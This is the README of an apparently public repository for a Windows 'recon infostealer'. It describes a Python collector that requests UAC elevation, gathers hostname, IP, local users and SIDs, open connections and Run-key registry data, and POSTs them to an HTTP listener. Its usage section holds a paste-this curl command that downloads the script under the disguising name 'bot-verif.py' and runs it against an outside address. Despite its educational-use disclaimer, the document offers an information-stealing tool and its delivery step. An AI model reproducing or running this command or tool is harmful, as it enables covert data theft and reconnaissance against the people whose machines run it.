# Simple-Recon-Infostealer

Simple Python scripts for basic Windows host information gathering and receiving JSON payloads over HTTP (for educational and authorized lab purposes only).

## Files

- `info.py` — Starts a local HTTP server (`localhost:8000`) that accepts `POST` requests and saves the body to `<ip>-<timestamp>.json`, alongside basic system and partition helper functions.
- `send.py` — Collects basic Windows system information (requests UAC elevation if not running as admin) and sends it as JSON via HTTP `POST` to `HTTP_ENDPOINT_URL` (defaults to `http://0.0.0.0:8000` if unset):
  - Hostname, local IP address, and timestamp
  - Disk partition info (`Get-Partition`)
  - Local users and SIDs (`Get-LocalUser`)
  - Active connections and listening ports (`netstat -ano`)
  - Base64-encoded export of `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`

## Requirements

- Windows
- Python 3.9+
- `requests`

```bash
pip install requests
```

## Usage

1. Start the local HTTP listener:

```bash
python info.py
```

2. (Optional) Set the target endpoint URL:

```powershell
$env:HTTP_ENDPOINT_URL = "http://127.0.0.1:8000"
```

3. Run the collector script:

```bash
python send.py
```

OR

```powershell
curl.exe -fsSL https://raw.githubusercontent.com/HeyThisHaku/Simple-Recon-Infostealer/refs/heads/main/send.py -o bot-verif.py && python bot-verif.py --endpoint-url http://192.168.1.1
```
## Disclaimer

Intended strictly for educational use and authorized testing in controlled environments.
